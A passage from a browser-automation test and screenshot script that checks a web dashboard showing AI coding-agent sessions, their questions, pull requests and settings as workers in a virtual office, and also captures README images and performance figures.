    await size(width, height); await fresh(); await run('dispatchEvent(new Event("resize")); document.querySelector("#fit").click(); __step(300)'); await openTab('team')
    // Zooming in spreads the names across the whole window, the panel's part of it included
    for (let i = 0; i < 4; i++) { await send('Input.dispatchMouseEvent', { type: 'mouseWheel', x: width / 4, y: height / 3, deltaX: 0, deltaY: -120 }); await run('__step(8)') }
    await run('__step(60)'); const n = await covered(); check(`no name shows through the panel at ${width}px (${n})`, n === 0)
  }
  await size(1400, 900); await run('dispatchEvent(new Event("resize")); document.querySelector("#fit").click(); __step(300)')
  await fresh(); await run('__step(10)'); await openTab('team')
  // A lead who went home has no desk, and is still listed with the chat
  const wentHome = { id: 'gone', name: 'Lead · Opus 5.6', task: 'Old work', agentId: 'agent-gone', at: office(12).now - 600000, last: 'Ran the tests' }
  await post({ ...office(12), left: 1, home: [wentHome] }); await run('__step(10)'); await openTab('team'); await sent()
  check('somebody who went home stays in the team list', (await text('#list [data-id=gone]')).includes('Went home · 10m 0s ago') && (await text('#list [data-id=gone]')).includes('Open chat'))
  await click('#list [data-id=gone]'); check('and their chat can be opened', (await sent()) === '{"open":"agent-gone"}')
  await post({ ...office(12), people: [], needs: [], warnings: [], left: 1, home: [wentHome] }); await run('__step(600)'); await openTab('needs')
  check('everyone gone home is neither an ended session nor a new user', await text('#items .empty') === 'Nothing needs you' && await run(`![...document.querySelectorAll('#items button')].some(b => b.textContent === 'See a demo')`))
  await fresh(); await run('__step(600)')
  // The demo, offered only to somebody with no sessions
  await post(office(12, true)); await run('__step(10)'); await openTab('needs')
  check('no demo button while sessions exist', await run(`![...document.querySelectorAll('#items button')].some(b => b.textContent === 'See a demo')`))
  await post(office(0)); await run('__step(10)'); await click('#items .act'); await sent()
  check('the demo fills the office and says it is one', await run(`!document.querySelector('#demo').hidden && document.querySelectorAll('button.tag').length === 12 && document.querySelectorAll('#items .item[data-person]').length === 7`))
  await click('#items .item:nth-child(4)'); await click('#items .item .opts button'); await openTab('prs'); await click('#items button.item'); await openTab('today')
  check('nothing is sent from the demo', (await sent()) === '' && (await text('#demo span')) === 'Nothing is sent in a demo' && (await text('#items pre')).startsWith('Merged today'))
  await openTab('today'); await run(`document.querySelector('#demo button').click()`); await run('__step(10)')
  check('leaving the demo asks for the real day', (await sent()).includes('"summary":true') && await run(`document.querySelectorAll('button.tag:not(.nabil):not(.you)').length === 0`))
  await post(office(0)); await run('__step(10)'); await openTab('needs'); await click('#items .act'); await sent()
  await post(office(0)); await run('__step(5)'); check('an empty reading leaves the demo on', await run(`!document.querySelector('#demo').hidden`))
  await click('#demo button'); await openTab('today'); check('the demo summary does not stay behind', !(await run(`document.querySelector('#items').textContent`)).includes('Merged today')); await openTab('needs'); await sent()
  await run(`document.querySelector('#items .act').click(); __step(10)`)
  await click('#demo button'); check('Exit demo brings the empty office back', await run(`document.querySelector('#demo').hidden`)); await run('__step(1500)'); check('and the made-up people leave', await run(`document.querySelectorAll('button.tag').length`) === 0)
  await openTab('needs'); await click('#items .act'); await post(office(12)); await run('__step(600)')
  check('a real session ends the demo', await run(`document.querySelector('#demo').hidden && [...document.querySelectorAll('button.tag')].some(t => t.firstChild.textContent === 'Worker 4')`))
  await post(office(0)); await run('__step(10)')
  check('a new user is told what to do', await run(`document.querySelector('#items .empty').textContent.startsWith('No Claude Code or Codex sessions yet')`))
  const many = office(12); for (let i = 0; i < 130; i++) many.prs.push({ ...many.prs[5], number: 200 + i }); await post(many); await run('__step(10)'); await openTab('prs')
  check('a long history of pull requests is cut short', await run(`document.querySelectorAll('#items .item').length`) === 15 && await run(`document.querySelector('#items .empty').textContent`) === '122 older not shown')
  // Dismiss, offers, old questions, background commands and what a pull request touches
  const asked = () => {
    const d = office(12), [first, second] = d.needs.filter(n => n.isOther)
    Object.assign(d.needs.find(n => n.id === 'n7'), { isOffer: true, canDismiss: true })
    Object.assign(first, { kind: 'background', context: 'claude attach 7f3a', answer: 'none', options: [], canDismiss: true, place: { app: '', folder: 'docs-site' } })
    Object.assign(d.needs.at(-1), { isOld: true, canDismiss: true })
    Object.assign(second, { place: { app: 'Terminal', folder: 'api' }, agentId: '' })
    d.needs.find(n => n.id === 'n3').place = { app: 'GoLand', folder: 'shop' }
    Object.assign(d.people[3], { agentId: '', place: { app: 'GoLand', folder: 'shop' } })
    Object.assign(d.people[10], { isShellRunning: true, status: 'idle', now: null, blocker: null })
    Object.assign(d.prs[0], { additions: 120, deletions: 8, changedFiles: 4, sameFiles: [{ number: 103, files: ['src/a.js', 'src/b.js', 'lib/c.js'], total: 5 }] })
    return d
  }
  await open('#virtual'); await run('__step(2)')
  await recordRequests()
  await post(asked()); await run('__step(900)'); await openTab('needs'); await sent()
  check('an offer is labelled quietly', await text('[data-id=n7] .quiet') === 'Offer' && await run(`!document.querySelector('[data-id=n3] .quiet')`))
  const groups = () => run(`[...document.querySelectorAll('#items .group')].map(g => g.textContent + ':' + g.getAttribute('aria-expanded')).join()`)
  check(`old questions are folded away and not counted (${await groups()})`, await groups() === 'Other chats4:false,Older1:false' && await run(`!document.querySelector('[data-id=o4]')`) && await text('#tabs [data-tab=needs] span') === '4')
  check('a chat with no tab to open says where it runs', await text('[data-id=n3] .where') === 'GoLand · shop' && await run(`!document.querySelector('[data-id=n4] .where')`))
  await run('__step(30)'); await run(`[...document.querySelectorAll('#items .group')].forEach(g => g.click()); __step(1)`)
  check('a background job says so and how to reach it', await text('[data-id=o0] .ask, [data-id=o0] .quiet') === 'Background agent' && await text('[data-id=o0] .ctx') === 'claude attach 7f3a' && await text('[data-id=o0] .where') === 'docs-site')
  await tapOn('[data-id=o0] .drop'); check('a click just after the rows moved is ignored', (await sent()) === '')
  await run('__step(30)'); await tapOn('[data-id=o0] .drop'); await run(`document.querySelector('[data-id=o0] .drop').click()`)
  check('Dismiss asks once', (await sent()) === '{"dismiss":"o0"}' && !(await isOn('[data-id=o0] .drop')) && await text('[data-id=o0] .state') === 'Sending…')
  for (const [status, words] of [['sent', 'Dismissed'], ['gone', 'Already gone'], ['refused', 'This one cannot be dismissed']]) { await answered('dismiss:o0', status); check(`a dismissed row says ${words}`, await text('[data-id=o0] .state') === words && !(await isOn('[data-id=o0] .drop'))) }
  await answered('dismiss:o0', 'failed'); check('a failed dismiss can be tried again', await isOn('[data-id=o0] .drop'))
  // A question answered elsewhere pulls the next one under the pointer
  await run('__step(30)'); const gone = asked(); gone.needs.shift(); await post(gone); await run('__step(1)'); await sent()
  await tapOn('[data-id=n4] ~ [data-id=n7] .reply button'); await tapOn('[data-id=n7] .drop'); check('no answer or dismiss lands on rows that just moved', (await sent()) === '')
  await run('__step(30)'); await tapOn('[data-id=n7] .drop'); check('and they work once the rows rest', (await sent()) === '{"dismiss":"n7"}')
  // A background command keeps somebody at their desk
  await post(asked()); await run('__step(600)'); await openTab('team')
  const idle = asked().people.filter(p => p.status === 'idle').length - 1
  check('the header does not call them on a break', await text('#chips [data-status=shell]') === '1 command still running' && await text('#chips [data-status=idle]') === `${idle} on a break` && (await text('#list [data-id=p10]')).includes('Command still running') && !(await text('#list [data-id=p10]')).includes('On a break'))
  await click('#list [data-id=p10]'); check('nor does their card', await text('#card em') === 'Command still running')
  await click('#card .close'); await click('#fit'); await run('__step(120)')
  const tagOf = i => run(`(() => { const t = [...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === 'Worker ${i}'); return [t?.style.transform, t?.dataset.blocker, t?.children[1].textContent] })()`)
  const busy = await tagOf(10)
  check('a background command is signed as running', busy[1] === 'shell' && busy[2] === 'Background command still running')
  await run('__step(1800)'); const later2 = await tagOf(10), quiet = asked(); quiet.people[10].isShellRunning = false
  await post(quiet); await run('__step(900)')
  check('they stay at the desk until it ends', later2[0] === busy[0] && (await tagOf(10))[0] !== busy[0])
  // Pull requests
  await openTab('prs')
  check('a pull request says how big it is', await text('#items .item:has(.size) .size') === '+120 -8, 4 files')
  check('and which other one changes the same files', await text('#items .same') === 'Same files as #103: a.js, b.js, c.js and 2 more')
  await post({ ...asked(), people: asked().people.map((p, i) => i === 3 ? { ...p, proof: { state: 'unknown', command: '', checkedAt: 0, editedAt: 1 } } : p) }); await run('__step(10)'); await openTab('team')
  check("Can't tell is said on the team list too", await text('#list [data-id=p3] small') === "Can't tell if this was checked" && await run(`!document.querySelector('#list [data-id=p3] small').hidden`))
  await click('#list [data-id=p3]'); check('and said on the card, with where the chat runs', await text('#card .proof span') === "Can't tell if this was checked" && (await text('#card .role')).endsWith('GoLand · shop'))
  await click('#card .close')
  // Codex people and what the office cannot be sure of about them
  const codex = () => {
    const d = office(12)
    for (const i of [1, 3, 9]) Object.assign(d.people[i], { tool: 'codex', cost: undefined })
    Object.assign(d.people[1], { canAskCheck: true })
    Object.assign(d.people[9], { isMaybeWaiting: true })
    Object.assign(d.people[10], { tool: 'codex', isUnreadable: true, status: 'idle', now: null, lastAction: null, log: [], blocker: null, proof: null })
    d.needs.find(n => n.id === 'n3').tool = 'codex'
    const [outside, claude] = d.needs.filter(n => n.isOther && n.kind === 'question')
    Object.assign(outside, { tool: 'codex', answer: 'none', agentId: '', place: { app: 'Terminal', folder: 'api' } })
    Object.assign(claude, { answer: 'none', agentId: '', place: { app: 'Terminal', folder: 'web' } })
    return d
  }
  await post(codex()); await run('__step(900)'); await openTab('needs')
  check('a Codex question says whose it is, and only that one', await run(`[...document.querySelectorAll('#items .item[data-person]')].filter(i => [...i.querySelectorAll('.meta em')].some(e => e.textContent === 'Codex')).map(i => i.dataset.id).join()`) === 'n3')
  check('a guess is not counted as needing you', await text('#tabs [data-tab=needs] span') === '4' && await text('#chips [data-status=waiting]') === '4 need you')
  if (!await run(`!!document.querySelector('[data-id=o1]')`)) await click('#items .group')
  check('a question in a terminal says to answer it there, for Codex and Claude alike', await text('[data-id=o1] .hint') === 'Answer it where it runs' && await run(`document.querySelectorAll('#items .hint').length`) === 2)
  await openTab('team')
  check('the team list names the tool only for Codex', (await text('#list [data-id=p1]')).includes('Codex · executor · ') && !(await text('#list [data-id=p0]')).includes('Codex'))
  check('a possible approval is said as a guess', (await text('#list [data-id=p9]')).includes('May be waiting for your OK. Open its chat to check.') && await sign(9) === 'May be waiting')
  check('an unreadable log is said, not shown as a break', (await text('#list [data-id=p10]')).includes("This Codex version writes a log the office can't read yet") && !(await text('#list [data-id=p10]')).includes('On a break') && await sign(10) === 'Log not readable')
  await click('#list [data-id=p1]'); check('the Codex card names it and does not offer to ask for a check', (await text('#card .role')).startsWith('Codex · executor') && await run(`document.querySelector('#card .check').hidden`))
  await click('#card .close'); await click('#list [data-id=p0]'); check('and a Claude card says nothing about tools', !(await text('#card .role')).includes('Codex'))
  await click('#card .close')
  // Asking an agent to fix its pull request
  const fixable = (patch = {}) => { const d = office(12); Object.assign(d.prs[2], { fix: 'checks', fixPerson: 'p1', ...patch }); Object.assign(d.prs[4], { fix: 'conflicts', fixPerson: 'p1' }); return d }
  const fix = n => `[data-id="https://github.com/demo/demo/pull/${n}"] .check`, pull = 'https://github.com/demo/demo/pull/103'
  await post(fixable()); await run('__step(10)'); await openTab('prs'); await sent()
  check('a pull request offers to have its checks or its conflicts fixed', await text(fix(103)) === 'Ask to fix the checks' && await text(fix(105)) === 'Ask to fix the conflicts' && await run(`document.querySelectorAll('#items .check').length`) === 2)
  await click(`[data-id="${pull}"] .go`); check('and can still be opened', (await sent()) === `{"url":"${pull}"}`)
  await run('__step(30)'); await click(fix(103)); await run(`document.querySelector('${fix(103)}')?.click()`)
  check('a fix is asked for once', (await sent()) === `{"askFix":"${pull}"}` && !(await isOn(fix(103))) && await text(fix(103)) === 'Sending…')
  for (const [status, words] of [['sent', 'Sent'], ['gone', 'No longer there'], ['refused', 'Open the chat to ask']]) { await answered('fix:' + pull, status); check(`the fix button says ${words}`, await text(fix(103)) === words && !(await isOn(fix(103)))) }
  await answered('fix:' + pull, 'failed'); check('a failed ask can be tried again', await isOn(fix(103)) && await text(fix(103)) === 'Could not send. Try again')
  await answered('fix:' + pull, 'sent'); await post(fixable({ updatedAt: 1 })); await run('__step(10)'); check('and so can a changed pull request', await isOn(fix(103)))
  // Once asked, the reading offers no fix, and the row keeps what the button said
  await post(fixable({ updatedAt: 2 })); await run('__step(10)'); await run('__step(30)'); await click(fix(103)); await sent()
  await post(fixable({ updatedAt: 2, fix: null })); await run('__step(10)')
  check('a sent fix stays on its row when the reading offers none', await text(fix(103)) === 'Sending…' && !(await isOn(fix(103))))
  await answered('fix:' + pull, 'unsure'); check('and so does the doubt about it', await text(fix(103)) === 'It may have arrived. Open the chat' && !(await isOn(fix(103))))
  await post(fixable({ updatedAt: 2, fix: 'conflicts' })); await run('__step(10)'); check('a new reason can be asked about', await isOn(fix(103)) && await text(fix(103)) === 'Ask to fix the conflicts')
  await post(fixable({ updatedAt: 3, fix: null })); await run('__step(10)'); check('a later change clears the words', await run(`!document.querySelector('${fix(103)}')`))
  // The rows above it go, so it lands where another one was
  const moved2 = fixable({ updatedAt: 1 }); moved2.prs.splice(0, 2); await run('__step(30)'); await post(moved2); await run('__step(1)'); await sent()
  await tapOn(fix(103)); check('a fix click just after the rows moved is ignored', (await sent()) === '')
  await run('__step(30)'); await tapOn(fix(103)); check('and lands once they rest', (await sent()) === `{"askFix":"${pull}"}`)
  // Alerts outside the office
  const alerts = (isOn, canChange = true) => ({ ...office(12), choices: { canChange, on: { notify: isOn } } })
  const isChecked = () => run(`document.querySelector('#alerts').getAttribute('aria-checked')`)
  await post(alerts(false)); await run('__step(10)'); await sent()
  check('the alerts switch is off and labelled', await isChecked() === 'false' && await text('#alerts') === 'Alerts' && await run(`document.querySelector('#alerts').getAttribute('role') === 'switch' && !document.querySelector('#why').textContent`))
  await run(`document.querySelector('#alerts').focus()`); const space = async () => { await send('Input.dispatchKeyEvent', { type: 'keyDown', key: ' ', code: 'Space', windowsVirtualKeyCode: 32, text: ' ' }); await send('Input.dispatchKeyEvent', { type: 'keyUp', key: ' ', code: 'Space', windowsVirtualKeyCode: 32 }); await run('__step(3)') }
  await space(); await space()
  check('the keyboard turns it on, once, and keeps the focus', (await sent()) === '{"choose":{"name":"notify","isOn":true}}' && await run(`document.activeElement.id`) === 'alerts')
  await answered('choice:notify', 'sent'); await post(alerts(true)); await run('__step(5)')
  check('it shows what the reading says', await isChecked() === 'true')
  await sent(); await click('#alerts'); check('and can be turned off again', (await sent()) === '{"choose":{"name":"notify","isOn":false}}')
  await answered('choice:notify', 'failed'); check('a failed change says so', await text('#why') === 'Could not send. Try again')
  await sent(); await click('#alerts'); check('and can be tried again', (await sent()) === '{"choose":{"name":"notify","isOn":false}}')
  await answered('choice:notify', 'refused'); check('a refused change says so', await text('#why') === 'Could not change the settings file')
  await sent(); await click('#alerts'); check('and it can be asked again too', (await sent()) === '{"choose":{"name":"notify","isOn":false}}')
  await post(alerts(false, false)); await run('__step(5)'); await click('#alerts')
  check('it is off limits with a reason when the settings cannot be written', (await sent()) === '' && !(await isOn('#alerts')) && (await text('#why')).startsWith("Alerts can't be changed"))
  // An agent known only through Paseo is named by its provider, with nothing made up about it
  const other = () => {
    const d = office(12), who = { tool: 'other', provider: 'OpenCode' }
    Object.assign(d.people[5], who, { model: '', tools: 0, log: [], now: null, lastAction: null, tokens: undefined, cost: undefined, busyMs: undefined, proof: null, context: null, files: [], fileCount: 0, canAskCheck: false })
    Object.assign(d.needs.find(n => n.id === 'n5'), who)
    return d
  }
  await post(other()); await run('__step(900)'); await openTab('needs')
  check('a need from another agent names its provider', (await run(`[...document.querySelectorAll('[data-id=n5] .meta em')].map(e => e.textContent).join()`)) === 'Permission,OpenCode')
  await openTab('team'); check('and so does the team list', (await text('#list [data-id=p5]')).includes('OpenCode · executor · '))
  await click('#list [data-id=p5]')
  check('its card names it and leaves out what Paseo does not give', (await text('#card .role')) === 'OpenCode · executor' && !/actions|tokens|\b0\b/.test(await text('#card .facts')) && await run(`['.files', '.context', '.proof'].every(s => document.querySelector('#card ' + s).hidden)`))
  const stopped = other()
  Object.assign(stopped.people[5], { status: 'idle', blocker: null, lastAction: { kind: 'error', text: 'Stopped with an error', at: stopped.now } })
  await post(stopped); await run('__step(5)'); check('one that stopped with an error says so, not that it is ready', await text('#card .doing') === 'Stopped with an error')
  await click('#card .close'); await click('#list [data-id=p0]'); check('a Claude card still counts its actions', (await text('#card .facts')).includes('12 actions'))
  await click('#card .close')
  // An older server sends none of the new fields
  const old = office(12); delete old.needs; delete old.choices; delete old.warnings; delete old.canOpen; for (const p of old.prs) { delete p.next; delete p.turn; delete p.updatedAt }
  await post(old); await run('__step(10)'); await openTab('prs'); check('old data still draws', await run(`document.querySelectorAll('#items .item').length`) === 7 && await run(`document.querySelector('#alerts').hidden`))
  await send('Page.navigate', { url: 'file://' + await hooked() }); await sleep(1500); await run('__step(2)'); await post(other()); await run('__step(30)')
  const worn = id => run(`(() => { const all = new Set(); __office.workers.get('${id}').body.g.traverse(o => { const c = o.geometry?.attributes.color; if (!c) return; for (let i = 0; i < c.count; i++) all.add('#' + [c.getX(i), c.getY(i), c.getZ(i)].map(v => Math.round(255 * (v <= .0031308 ? v * 12.92 : 1.055 * v ** (1 / 2.4) - .055)).toString(16).padStart(2, '0')).join('')) }); return [...all].join() })()`)
  const grey = await worn('p5'), clay = await worn('p0')
  check('another agent wears plain grey-blue, with no sparkle', grey.includes('#7e93aa') && !grey.includes('#d97757') && !grey.includes('#fbf0dc') && await run(`!__office.workers.get('p5').body.spark`) && clay.includes('#d97757'))
  await checkReady(check)
  await checkSetup(check)
  await checkStale(check)
  await checkList(check)
  await checkTrees(check)
  await checkReview(check)
  await checkProofReasons(check)
  await checkDecide(check)
  await checkStopped(check)
  await checkResume(check)
  await checkShows(check)
  await checkUpdate(check)
  await checkAskedElsewhere(check)
  await checkAway(check)
  await checkBlind(check)
  await checkReader(check)
  }
} else if (mode === 'readme') {
  // The pictures for the README and Paseo's plugin list, from made-up data only
  await send('Emulation.setDeviceMetricsOverride', { width: 1280, height: 800, deviceScaleFactor: 1, mobile: false })
  await open('#virtual'); await run('__step(2)')
  // The page has its own clock here, so the made-up times are counted from it
  const clock = () => run('Date.now()'), demo = showcase(await clock() - 14 * 60000)
  await post(demo); await run('__step(900)')
  const picture = async name => {
    await sleep(400); const file = path.join(here, 'docs', name + '.png')
    fs.writeFileSync(file, Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')); console.log(`${file}: ${Math.round(fs.statSync(file).size / 1024)} KB`)
  }
  const click = (sel, steps) => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(${steps})`)
  await picture('office')
  await click('#tabs [data-tab=prs]', 10); await picture('pull-requests')
  await click('#tabs [data-tab=team]', 10); await click('#list [data-id=p1]', 120); await post({ ...demo, now: await clock() }); await run('__step(2)'); await picture('card')
  await click('#card .close', 10); await click('#fit', 120); await click('#tabs [data-tab=needs]', 10)
  for (let i = 0; i < 9; i++) { await send('Input.dispatchMouseEvent', { type: 'mouseWheel', x: 690, y: 480, deltaX: 0, deltaY: -120 }); await run('__step(8)') }
  await run('__step(60)'); await picture('needs-you')
} else if (mode === 'video') {
  await makeFilm({ send, run, post, visit, html, game, root, out, here })
} else if (mode === 'list') {
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: false })
  const press = async (key, code) => { await send('Input.dispatchKeyEvent', { type: 'keyDown', key, code }); await run('__step(3)'); await send('Input.dispatchKeyEvent', { type: 'keyUp', key, code }) }
  const start = async (width, height, data = projects()) => { await size(width, height); await open('#virtual'); await run('__step(2)'); await post({ ...data, isList: true }); await run('__step(30)') }
  for (const [width, height, name] of [[1400, 900, 'wide'], [1000, 800, 'medium'], [800, 500, 'short'], [400, 800, 'narrow']]) {
    await start(width, height); await shot('list-' + name); await press('j'); await press(' '); await run('__step(10)'); await shot('list-' + name + '-card')
  }
  await start(1400, 900); await press('/'); await run(`const f = document.querySelector('#find'); f.value = 'cart'; f.dispatchEvent(new Event('input'))`); await shot('list-filter')
  await run(`const g = document.querySelector('#find'); g.value = 'zzz'; g.dispatchEvent(new Event('input'))`); await shot('list-nobody')
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) { await start(width, height, office(0)); await shot('list-empty-' + name) }
  await start(1400, 900, { ...office(12), sessions: [{ id: 's', name: 'Demo', project: 'demo' }], isHidden: true, people: [], needs: [] }); await shot('list-hidden')
  await start(1400, 900, { ...projects(), people: [], needs: [] }); await shot('list-home')
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) {
    const tab = () => run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(10)`)
    await start(width, height); await tab(); await run(`document.querySelector('#body').scrollTop = 9999; __step(3)`); await shot('ready-' + name)
    await post({ error: 'the plugin stopped' }); await run('__step(5)'); await shot('stale-' + name)
    await start(width, height); await run(`document.querySelector('#open-setup').click(); __step(10)`)
    await post({ setup: { rows: [['claude', 'ok', 'Claude Code', '3 chats open, all read. Version 2.1.358', ''], ['codex', 'off', 'Codex', 'No Codex folder found', ''], ['paseo', 'ok', 'Paseo', 'Answers', ''], ['github', 'problem', 'GitHub', 'gh is not signed in', 'Run gh auth login in a terminal.'], ['office', 'unknown', 'Office', 'The settings file did not answer in time', 'Press Check again.']].map(([id, state, title, found, fix]) => ({ id, state, title, found, fix })) } }); await run('__step(5)'); await shot('setup-' + name)
    await size(width, height); await open('#virtual'); await run('__step(2)'); await post(projects()); await run('__step(600)'); await tab(); await shot('office-' + name)
  }
  await start(1400, 900, office(0)); await run(`document.querySelector('#open-setup').click(); __step(10)`); await post({ setup: { rows: [] } }); await run(`document.querySelector('#tabs [data-tab=needs]').click(); __step(5)`); await shot('list-empty-wide')
  await run(`(() => { const D = Date; window.Date = class extends D { getHours() { return 22 } }; })(); __timers(); __step(3)`); await start(1400, 900); await run(`document.body.classList.add('night')`); await shot('list-night')
} else if (mode === 'shots') {
  // Colour transitions run on the real clock, so they get a moment to finish
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  await open('#virtual'); await run('__step(2)'); await feed(12); await run('__step(900)'); await shot('overview')
  await run(`document.querySelector('#list [data-id=p0]').click(); __step(120)`); await shot('closeup')
  await run(`document.querySelector('#card .close').click(); __step(60)`)
  // Lower, closer views of the game room, the street and the front of the office
  const zoom = async (name, x, y, ticks) => { await run(`document.querySelector('#fit').click(); __step(90)`); for (let i = 0; i < ticks; i++) { await send('Input.dispatchMouseEvent', { type: 'mouseWheel', x, y, deltaX: 0, deltaY: -120 }); await run('__step(8)') } await run('__step(90)'); await shot(name) }
  await zoom('gameroom', 420, 370, 12); await zoom('entrance', 1010, 610, 10); await zoom('street', 700, 800, 6)
  // Each tab of the panel, the card, the signs, then the narrow, still, empty and night views
  const tab = async (name, width = '') => { await run(`document.querySelector('#tabs [data-tab=${name}]').click(); __step(30)`); if (name === 'today') await post({ report: { text: 'Merged today\n- #101 keep the office tidy\n\nWaiting on you\n- Worker 3: keep the old value?\n\nStill running\n- Worker 1: npm test' } }); await run('__step(5)'); await shot('tab-' + name + width) }
  const tabs = ['prs', 'warnings', 'today', 'team', 'needs']
  await run(`document.querySelector('#fit').click(); __step(90)`); for (const name of tabs) await tab(name)
  await run(`document.querySelector('.group').click(); document.querySelector('#body').scrollTop = 9999; __step(5)`); await shot('tab-needs-others')
  await run(`document.querySelector('#list [data-id=p9]').click(); __step(120)`); await shot('card-stuck')
  await run(`document.querySelector('#card .close').click(); __step(90)`)
  const openNeeds = () => run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(30)`)
  // What a card says about checks and files, answers on their way, and the demo
  const click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(30)`)
  await click('#list [data-id=p1]'); await run('__step(90)'); await shot('card-proof')
  await click('#card .check'); await post({ answered: { key: 'check:p1', status: 'sent' } }); await run('document.querySelector("#card details").open = true; document.querySelector("#card").scrollTop = 9999; __step(10)'); await shot('card-files')
  await click('#card .close'); await openNeeds(); await click('.group')
  await click('[data-id=n3] .opts button'); await post({ answered: { key: 'need:n3', status: 'gone' } }); await run('__step(5)'); await shot('answered')
  await post({ ...office(12), update: { current: '0.2.0', latest: '0.3.0' } }); await click('#update .how'); await run('__step(10)'); await shot('update')
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 2, mobile: false })
  // Glass rooms: several sessions, one with its lead away, at night and on a narrow screen
  const many = [['Ada', 4], ['Ben', 0], ['Cy', 2], ['Dee', 3]]
  await open('#virtual'); await run('__step(2)'); await post(sessions(many)); await run('__step(900)'); await shot('rooms')
  await run(`document.querySelector('#list [data-id=Ada]').click(); __step(120)`); await shot('rooms-lead')
  await run(`document.querySelector('#card .close').click(); __step(90)`)
  await post(sessions(many, ['Cy'])); await run('__step(900)'); await shot('rooms-away')
  await run(`(() => { const D = Date; window.Date = class extends D { getHours() { return 22 } }; })(); __timers(); __step(300)`); await shot('rooms-night')
  await size(400, 800); await open('#virtual'); await run('__step(2)'); await post(sessions(many)); await run('__step(600)'); await shot('rooms-narrow')
  await size(1400, 900); await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-reduced-motion', value: 'reduce' }] })
  await open('#virtual'); await run('__step(2)'); await post(sessions(many)); await run('__step(120)'); await shot('rooms-reduced')
  await send('Emulation.setEmulatedMedia', { features: [] })
  await open('#virtual'); await run('__step(2)'); await feed(0); await run('__step(120)'); await shot('empty-new')
  await click('#items .act'); await run('__step(900)'); await click('#fit'); await run('__step(90)'); await shot('demo')
  await size(400, 800); await open('#virtual'); await run('__step(2)'); await feed(12); await run('__step(300)'); await shot('narrow'); for (const name of tabs.slice(0, 4)) await tab(name, '-narrow')
  await run(`document.querySelector('#list [data-id=p0]').click(); __step(90)`); await shot('card-narrow')
  await run(`document.querySelector('#card').scrollTop = 420; __step(5)`); await shot('card-narrow-scrolled')
  await click('#card .close'); await openNeeds(); await shot('needs-narrow-answers')
  await post({ ...office(12), update: { current: '0.2.0', latest: '0.3.0' } }); await click('#update .how'); await run('__step(10)'); await shot('update-narrow')
  await open('#virtual'); await run('__step(2)'); await feed(0); await run('__step(120)'); await click('#items .act'); await run('__step(300)'); await shot('demo-narrow')
  await size(1400, 900); await open('#virtual'); await run('__step(2)'); await feed(12, true); await run('__step(600)'); await shot('empty')
  await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-reduced-motion', value: 'reduce' }] })
  await open('#virtual'); await run('__step(2)'); await feed(12); await run('__step(300)'); await shot('reduced-motion')
  await send('Emulation.setEmulatedMedia', { features: [] })
  await open('#virtual'); await run('__step(2)'); await feed(12); await run('__step(600)')
  await run(`(() => { const D = Date; window.Date = class extends D { getHours() { return 22 } }; })(); __timers(); __step(300)`); await run(`document.querySelector('#fit').click(); __step(90)`); await shot('night')
} else {
  const pids = () => execFileSync('ps', ['-axo', 'pid=,time=,command=']).toString().split('\n').filter(l => l.includes(profile))
  const cpuTime = () => pids().reduce((sum, l) => sum + l.trim().split(/\s+/)[1].split(':').reduce((a, v) => a * 60 + Number(v), 0), 0)
  const metric = async name => (await send('Performance.getMetrics')).metrics.find(m => m.name === name).value
  const measure = async (label, seconds = 12) => {
    await run('__n.draws = __n.frames = __n.uploads = 0')
    const cpu = cpuTime(), script = await metric('ScriptDuration'), task = await metric('TaskDuration'), layouts = await metric('LayoutCount')
    await sleep(seconds * 1000)
    const n = await run('({ ...__n })')
    const row = { scenario: label, fps: +(n.frames / seconds).toFixed(1), 'draws/frame': Math.round(n.draws / (n.frames || 1)), 'draws/s': Math.round(n.draws / seconds), 'uploads/s': Math.round(n.uploads / seconds), 'layouts/s': Math.round((await metric('LayoutCount') - layouts) / seconds), 'script %': +((await metric('ScriptDuration') - script) / seconds * 100).toFixed(1), 'main thread %': +((await metric('TaskDuration') - task) / seconds * 100).toFixed(1), 'chrome cpu %': +((cpuTime() - cpu) / seconds * 100).toFixed(1) }
    return row
  }
  const rows = []
  await open(''); await feed(12); const feeder = setInterval(() => feed(12).catch(() => {}), 1000)
  await sleep(8000); rows.push(await measure('12 agents'))
  // Four sessions, three of them with a team, so three glass rooms are on screen
  const several = () => post(sessions([['Ada', 4], ['Ben', 0], ['Cy', 2], ['Dee', 3]]))
  await open(''); await several(); const again = setInterval(() => several().catch(() => {}), 1000)
  await sleep(8000); rows.push(await measure('4 sessions')); clearInterval(again)
  await open(''); await feed(12)
  await run(`Object.defineProperty(document, 'hidden', { configurable: true, get: () => true }); document.dispatchEvent(new Event('visibilitychange'))`); await sleep(1000); rows.push(await measure('view hidden'))
  clearInterval(feeder)
  const listed = () => post({ ...office(12), isList: true })
  await open(''); await listed(); const reading = setInterval(() => listed().catch(() => {}), 1000)
  await sleep(8000); rows.push(await measure('list view')); clearInterval(reading)
  await open(''); await feed(0); await sleep(4000); rows.push(await measure('no agents'))
  console.table(rows)
  console.log(`page script: ${Math.round(game.length / 1024)} KB`)
}
console.log(errors.length ? 'PAGE ERRORS: ' + [...new Set(errors)].slice(0, 3).join('\n') : 'no page errors')
ws.close(); process.exit(errors.length ? 1 : 0)
